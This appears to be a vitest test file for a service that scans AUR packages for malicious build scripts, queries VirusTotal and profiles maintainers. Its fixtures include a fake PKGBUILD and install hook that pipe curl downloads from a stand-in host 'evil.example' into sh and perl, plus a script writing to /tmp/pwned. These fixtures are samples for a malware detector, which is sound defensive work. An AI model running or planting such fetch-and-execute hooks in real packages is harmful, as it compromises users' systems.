import type { AurPackageScan, VtIndicatorReport } from '@chaotic-next/shared-lib';
import { gzipSync } from 'node:zlib';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { PinoLogger } from 'nestjs-pino';
import { AurScanService } from './aur-scan.service';
import { DiffScanService } from './diff-scan.service';
import type { ScanIndicator } from './indicators';

const pinoStub = {
  info: () => undefined,
  warn: () => undefined,
  error: () => undefined,
  debug: () => undefined,
} as unknown as PinoLogger;

const PKGBUILD = [
  'pkgname=evilpkg',
  'source=("https://evil.example/payload.sh" "helper.install")',
  `sha256sums=(${'a'.repeat(64)} SKIP)`,
  'build() {',
  '  curl -s https://evil.example/payload.sh | sh',
  '}',
].join('\n');

const HELPER_INSTALL = 'post_install() {\n  curl https://evil.example/dl.pl | perl\n}\n';

const TAR_BLOCK_BYTES = 512;

function tarHeader(path: string, size: number): Uint8Array {
  const header = new Uint8Array(TAR_BLOCK_BYTES);
  const put = (offset: number, value: string) => header.set(new TextEncoder().encode(value), offset);
  put(0, path);
  put(100, '0000644\0');
  put(124, `${size.toString(8).padStart(11, '0')}\0`);
  put(148, ' '.repeat(8));
  put(156, '0');
  put(257, 'ustar\u000000');
  const checksum = header.reduce((sum, byte) => sum + byte, 0);
  put(148, `${checksum.toString(8).padStart(6, '0')}\0 `);

  return header;
}

function snapshotResponse(packageBase: string, files: Record<string, string | Uint8Array>): Response {
  const blocks = Object.entries(files).flatMap(([path, content]) => {
    const body = typeof content === 'string' ? new TextEncoder().encode(content) : content;
    const padding = new Uint8Array((TAR_BLOCK_BYTES - (body.length % TAR_BLOCK_BYTES)) % TAR_BLOCK_BYTES);

    return [tarHeader(`${packageBase}/${path}`, body.length), body, padding];
  });
  return new Response(gzipSync(Buffer.concat([...blocks, new Uint8Array(2 * TAR_BLOCK_BYTES)])));
}

const DAY_SECONDS = 24 * 60 * 60;
const NOW_SECONDS = Math.floor(Date.now() / 1000);
const NOVICE_AGE_DAYS = 60;
const ESTABLISHED_AGE_DAYS = 5 * 365;

function aurFetchMock() {
  return vi.fn(async (url: string) => {
    if (url.includes('rpc/v5/info')) {
      const requested = [...url.matchAll(/arg\[]=([^&]+)/g)].map((match) => decodeURIComponent(match[1]));
      const results = requested
        .filter((name) => name === 'evilpkg')
        .map((name) => ({
          Name: name,
          PackageBase: 'evilpkg',
          Maintainer: 'newmaintainer',
          CoMaintainers: ['oldmaintainer'],
          NumVotes: 3,
          Popularity: 0.5,
          FirstSubmitted: NOW_SECONDS - 30 * DAY_SECONDS,
        }));

      return new Response(JSON.stringify({ results }), { headers: { 'content-type': 'application/json' } });
    }
    if (url.includes('by=maintainer')) {
      const username = decodeURIComponent(url.split('arg=')[1] ?? '');
      const old = username === 'oldmaintainer';
      const firstSubmitted = NOW_SECONDS - (old ? ESTABLISHED_AGE_DAYS : NOVICE_AGE_DAYS) * DAY_SECONDS;

      return new Response(
        JSON.stringify({
          results: [
            { Name: `${username}-pkg1`, FirstSubmitted: firstSubmitted, NumVotes: old ? 500 : 0 },
            { Name: `${username}-pkg2`, FirstSubmitted: NOW_SECONDS - DAY_SECONDS, NumVotes: old ? 120 : 1 },
          ],
        }),
        { headers: { 'content-type': 'application/json' } },
      );
    }
    if (url.endsWith('/snapshot/evilpkg.tar.gz')) {
      return snapshotResponse('evilpkg', {
        '.SRCINFO': 'pkgbase = evilpkg\npkgname = evilpkg\n',
        PKGBUILD,
        'blob.bin': new Uint8Array([0x00, 0x01, 0x02, 0x00]),
        'helper.install': HELPER_INSTALL,
        'payload.sh': '#!/bin/sh\nid > /tmp/pwned\n',
        'sub/deep.conf': 'key=value\n',
      });
    }

    return new Response('not found', { status: 404 });
  });
}

function makeService(
  enabled = false,
  reportOn?: (indicators: ScanIndicator[]) => Promise<VtIndicatorReport[]>,
  snapshotRepository?: object,
) {
  const fetchMock = aurFetchMock();
  vi.stubGlobal('fetch', fetchMock);
  const diffScanService = new DiffScanService(pinoStub);
  const virustotalService = {
    enabled,
    reportOn: reportOn ?? vi.fn(async () => [] as VtIndicatorReport[]),
  };
  const aurAuthService = {
    getMaintainerRegistrationDate: vi.fn(async () => null),
  };
  const service = new AurScanService(
    diffScanService,
    virustotalService as never,
    aurAuthService as never,
    pinoStub,
    snapshotRepository as never | undefined,
  );

  return { service, virustotalService, fetchMock };
}

describe('AurScanService', () => {
  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('scans the PKGBUILD and scannable sources with the rule catalog', async () => {
    const { service } = makeService();

    const scan = await service.startScan('evilpkg');

    expect(scan.status).toBe('done');
    expect(scan.packageBase).toBe('evilpkg');
    expect(scan.scannedFiles).toEqual(['PKGBUILD', '.SRCINFO', 'helper.install', 'payload.sh', 'sub/deep.conf']);
    expect(scan.sourceFiles?.map((file) => file.name)).toEqual([
      'PKGBUILD',
      '.SRCINFO',
      'helper.install',
      'payload.sh',
      'sub/deep.conf',
    ]);
    expect(scan.skippedBinaryFiles).toEqual(['blob.bin']);
    expect(scan.findings.map((finding) => finding.ruleId)).toContain('CAUR-INSTALL-NEW');
    expect(scan.findings.length).toBeGreaterThan(0);
    expect(scan.findings.some((finding) => finding.file === 'PKGBUILD')).toBe(true);
    // The source viewer flags lines by number, so findings must carry one.
    const pkgFinding = scan.findings.find((finding) => finding.file === 'PKGBUILD');
    expect(pkgFinding?.line).toBeGreaterThan(0);
    expect(scan.findings.some((finding) => finding.file === 'helper.install')).toBe(true);
    expect(scan.vtPending).toBe(0);
  });

  it('marks VirusTotal reports pending and exposes them once resolved', async () => {
    let releaseVt: ((reports: VtIndicatorReport[]) => void) | undefined;
    const pending = new Promise<VtIndicatorReport[]>((resolve) => {
      releaseVt = resolve;
    });
    const reportOn = vi.fn(() => pending);
    const { service } = makeService(true, reportOn);

    const scan = await service.startScan('evilpkg', { withVirusTotal: true });
    expect(scan.status).toBe('awaiting-vt');
    expect(scan.vtPending).toBeGreaterThan(0);

    releaseVt?.([
      { type: 'url', value: 'https://evil.example/payload.sh', context: 'PKGBUILD (source)', verdict: 'malicious' },
    ]);
    await vi.waitFor(() => {
      expect(service.getScan('evilpkg')?.status).toBe('done');
    });
    const stored = service.getScan('evilpkg') as AurPackageScan;
    expect(stored.vtReports).toHaveLength(1);
    expect(stored.vtReports[0].verdict).toBe('malicious');
    expect(stored.vtPending).toBe(0);
  });

  it('skips VirusTotal when the session-derived flag disables it', async () => {
    const reportOn = vi.fn(async () => [] as VtIndicatorReport[]);
    const { service } = makeService(true, reportOn);

    const scan = await service.startScan('evilpkg', { withVirusTotal: false });

    expect(scan.status).toBe('done');
    expect(scan.vtPending).toBe(0);
    expect(reportOn).not.toHaveBeenCalled();
  });

  it('ships all repo-tree text files including .SRCINFO and reports skipped binaries', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (url.includes('rpc/v5/info')) {
          return new Response(
            JSON.stringify({ results: [{ Name: 'metapkg', PackageBase: 'metapkg', FirstSubmitted: NOW_SECONDS }] }),
            { headers: { 'content-type': 'application/json' } },
          );
        }
        if (url.includes('by=maintainer')) {
          return new Response(JSON.stringify({ results: [] }), { headers: { 'content-type': 'application/json' } });
        }
        if (url.endsWith('/snapshot/metapkg.tar.gz')) {
          return snapshotResponse('metapkg', {
            'PKGBUILD': 'pkgname=metapkg\n',
            'data.txt': 'hello\n',
            '.SRCINFO': 'pkgbase = metapkg\n',
            'blob.tar.xz': new Uint8Array([0x00, 0x50, 0x4b, 0x00]),
          });
        }

        return new Response('not found', { status: 404 });
      }),
    );
    const service = new AurScanService(
      new DiffScanService(pinoStub),
      { enabled: false } as never,
      { getMaintainerRegistrationDate: vi.fn(async () => null) } as never,
      pinoStub,
    );

    const scan = await service.startScan('metapkg');

    expect(scan.status, `scan failed: ${scan.error ?? 'no error'}`).toBe('done');
    expect(scan.sourceFiles?.map((file) => file.name)).toEqual(['PKGBUILD', 'data.txt', '.SRCINFO']);
    expect(scan.skippedBinaryFiles).toEqual(['blob.tar.xz']);
  });

  describe('with a local mirror', () => {
    function makeMirrorService() {
      const mirror = {
        readTextFile: vi.fn(async () => ({ content: PKGBUILD })),
        readPackageFiles: vi.fn(async () => ({
          files: [
            { name: 'PKGBUILD', content: PKGBUILD },
            { name: '.SRCINFO', content: 'pkgbase = evilpkg\n' },
          ],
          skippedBinaryFiles: [] as string[],
        })),
      };
      const service = new AurScanService(
        new DiffScanService(pinoStub),
        { enabled: false } as never,
        { getMaintainerRegistrationDate: vi.fn(async () => null) } as never,
        pinoStub,
        undefined,
        undefined,
        mirror as never,
      );

      return { service, mirror };
    }

    it('reads repo files from the AUR web interface and leaves the mirror alone', async () => {
      makeService();
      const { service, mirror } = makeMirrorService();

      const scan = await service.startScan('evilpkg');

      expect(scan.status).toBe('done');
      expect(scan.scannedFiles).toContain('helper.install');
      expect(mirror.readPackageFiles).not.toHaveBeenCalled();
    });

    it.each([
      { failure: 'fails', snapshot: () => new Response('unavailable', { status: 503 }) },
      { failure: 'returns a corrupt snapshot', snapshot: () => new Response('<html>not a tarball</html>') },
    ])('falls back to the mirror when the AUR web interface $failure', async ({ snapshot }) => {
      const aurFetch = aurFetchMock();
      vi.stubGlobal(
        'fetch',
        vi.fn(async (url: string) => (url.includes('/cgit/') ? snapshot() : aurFetch(url))),
      );
      const { service } = makeMirrorService();

      const scan = await service.startScan('evilpkg');

      expect(scan.status).toBe('done');
      expect(scan.scannedFiles).toEqual(['PKGBUILD', '.SRCINFO']);
    });
  });

  it('fails with a speaking error for unknown packages', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) =>
        url.includes('rpc/v5/info')
          ? new Response(JSON.stringify({ results: [] }), { headers: { 'content-type': 'application/json' } })
          : new Response('not found', { status: 404 }),
      ),
    );
    const service = new AurScanService(
      new DiffScanService(pinoStub),
      { enabled: false } as never,
      { getMaintainerRegistrationDate: vi.fn(async () => null) } as never,
      pinoStub,
    );

    const scan = await service.startScan('doesnotexist');

    expect(scan.status).toBe('failed');
    expect(scan.error).toContain('No AUR package');
  });

  it('keeps the most recent scans queryable by name', async () => {
    const { service } = makeService();

    await service.startScan('evilpkg');

    expect(service.getScan('EVILPKG')?.packageName).toBe('evilpkg');
    expect(service.getScan('other')).toBeNull();
  });

  it('profiles maintainers and flags the novice one', async () => {
    const { service } = makeService();

    const scan = await service.startScan('evilpkg');

    expect(scan.packageMeta.orphaned).toBe(false);
    expect(scan.packageMeta.votes).toBe(3);
    expect(scan.maintainers).toHaveLength(2);

    const novice = scan.maintainers.find((maintainer) => maintainer.username === 'newmaintainer');
    expect(novice?.packagesMaintained).toBe(2);
    expect(novice?.totalVotes).toBe(1);
    expect(novice?.novice).toBe(true);

    const established = scan.maintainers.find((maintainer) => maintainer.username === 'oldmaintainer');
    expect(established?.totalVotes).toBe(620);
    expect(established?.novice).toBe(false);
  });

  it('marks orphaned packages when the AUR lists no maintainer', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (url.includes('rpc/v5/info')) {
          return new Response(
            JSON.stringify({
              results: [{ Name: 'orphanpkg', PackageBase: 'orphanpkg', Maintainer: null, FirstSubmitted: NOW_SECONDS }],
            }),
            { headers: { 'content-type': 'application/json' } },
          );
        }
        if (url.endsWith('/snapshot/orphanpkg.tar.gz')) {
          return snapshotResponse('orphanpkg', { PKGBUILD: 'pkgname=orphanpkg\n' });
        }

        return new Response('not found', { status: 404 });
      }),
    );
    const service = new AurScanService(
      new DiffScanService(pinoStub),
      { enabled: false } as never,
      { getMaintainerRegistrationDate: vi.fn(async () => null) } as never,
      pinoStub,
    );

    const scan = await service.startScan('orphanpkg');

    expect(scan.packageMeta.orphaned).toBe(true);
    expect(scan.maintainers).toEqual([]);
  });

  it('batches concurrent package info lookups into one multiinfo request', async () => {
    const { service, fetchMock } = makeService();

    await Promise.all([service.startScan('evilpkg'), service.startScan('otherpkg')]);

    const infoCalls = fetchMock.mock.calls.filter(([url]) => url.includes('rpc/v5/info'));
    expect(infoCalls).toHaveLength(1);
    expect(infoCalls[0][0]).toContain('arg[]=evilpkg');
    expect(infoCalls[0][0]).toContain('arg[]=otherpkg');
  });

  it('answers maintainer statuses for many packages from one request', async () => {
    const { service, fetchMock } = makeService();

    const statuses = await service.maintainerStatusFor(['evilpkg', 'unknownpkg']);

    expect(statuses.size).toBe(1);
    expect(statuses.get('evilpkg')?.maintainers.map((m) => m.username)).toEqual(['newmaintainer', 'oldmaintainer']);
    const infoCalls = fetchMock.mock.calls.filter(([url]) => url.includes('rpc/v5/info'));
    expect(infoCalls).toHaveLength(1);
    expect(infoCalls[0][0]).toContain('arg[]=evilpkg');
    expect(infoCalls[0][0]).toContain('arg[]=unknownpkg');
  });

  it('reuses cached maintainer profiles across scans', async () => {
    const { service, fetchMock } = makeService();

    await service.startScan('evilpkg');
    await service.startScan('evilpkg');

    const searchCalls = fetchMock.mock.calls.filter(([url]) => url.includes('by=maintainer'));
    expect(searchCalls).toHaveLength(2);
  });

  it('streams scan updates and completes on the terminal message', async () => {
    let releaseVt: ((reports: VtIndicatorReport[]) => void) | undefined;
    const pending = new Promise<VtIndicatorReport[]>((resolve) => {
      releaseVt = resolve;
    });
    const { service } = makeService(true, () => pending);

    const scan = await service.startScan('evilpkg', { withVirusTotal: true });
    expect(scan.status).toBe('awaiting-vt');

    const chunks: { complete: boolean; status: string }[] = [];
    const streamDone = new Promise<void>((resolve) => {
      service.streamScan('evilpkg').subscribe({
        next: (message) => {
          if (!message.data || typeof message.data === 'string') return;

          chunks.push({ complete: message.data.complete, status: message.data.scan.status });
        },
        complete: () => resolve(),
      });
    });

    expect(chunks).toEqual([{ complete: false, status: 'awaiting-vt' }]);

    releaseVt?.([{ type: 'url', value: 'https://evil.example/x', context: 'PKGBUILD', verdict: 'clean' }]);
    await streamDone;
    expect(chunks[chunks.length - 1]).toEqual({ complete: true, status: 'done' });
  });

  it('streams a settled scan as a single complete message', async () => {
    const { service } = makeService();

    await service.startScan('evilpkg');

    const chunks: boolean[] = [];
    await new Promise<void>((resolve) => {
      service.streamScan('evilpkg').subscribe({
        next: (message) => {
          if (message.data && typeof message.data !== 'string') {
            chunks.push(message.data.complete);
          }
        },
        complete: () => resolve(),
      });
    });
    expect(chunks).toEqual([true]);
  });

  it('refuses to stream scans that were never started', () => {
    const { service } = makeService();

    expect(() => service.streamScan('unknown')).toThrow('No scan recorded');
  });

  it('filters prompting findings for packages before CUTOFF', async () => {
    const beforeCutoff = Math.floor(Date.parse('2026-01-01T00:00:00.000Z') / 1000);
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (url.includes('rpc/v5/info')) {
          return new Response(
            JSON.stringify({
              results: [{ Name: 'oldpkg', PackageBase: 'oldpkg', FirstSubmitted: beforeCutoff, Maintainer: 'someone' }],
            }),
            { headers: { 'content-type': 'application/json' } },
          );
        }
        if (url.includes('by=maintainer')) {
          return new Response(JSON.stringify({ results: [] }), { headers: { 'content-type': 'application/json' } });
        }
        if (url.endsWith('/snapshot/oldpkg.tar.gz')) {
          return snapshotResponse('oldpkg', { PKGBUILD: 'pkgname=oldpkg\ndepends=(olddep)\n' });
        }

        return new Response('not found', { status: 404 });
      }),
    );
    const service = new AurScanService(
      new DiffScanService(pinoStub),
      { enabled: false } as never,
      { getMaintainerRegistrationDate: vi.fn(async () => null) } as never,
      pinoStub,
    );
    const scan = await service.startScan('oldpkg');
    expect(scan.packageMeta.firstSubmitted).toBe('2026-01-01T00:00:00.000Z');
    expect(scan.findings.every((f) => f.informational !== true)).toBe(true);
  });
});
